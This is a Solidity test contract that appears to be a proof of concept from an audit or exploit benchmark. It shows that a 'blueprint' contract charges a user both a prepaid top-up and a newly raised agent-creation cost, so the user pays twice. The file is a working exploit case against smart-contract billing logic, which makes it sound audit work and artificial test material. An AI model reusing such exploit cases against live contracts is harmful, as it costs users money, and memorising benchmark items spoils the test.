// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_212_L07_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    uint256 internal constant TOPUP = 100e18;
    uint256 internal constant COST = 100e18;

    function _setupCosts() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function _userTopUp() private {
        mockToken.mint(USER, TOPUP + COST);
        vm.startPrank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), TOPUP);
        vm.stopPrank();
    }

    function _ownerRaisesCost() private {
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _userCreatesAgent() private {
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(USER);
        blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        _setupCosts();
        _userTopUp();
        _ownerRaisesCost();
        _userCreatesAgent();

        // The top-up credit is still sitting unused in the contract.
        assertEq(
            blueprint.userTopUpMp(USER, address(mockToken)),
            TOPUP,
            "top-up credit should have been consumed"
        );

        // User paid TOPUP + COST, i.e. was charged twice.
        assertEq(
            mockToken.balanceOf(USER),
            0,
            "user should not have been charged both top-up and fresh cost"
        );
    }
}
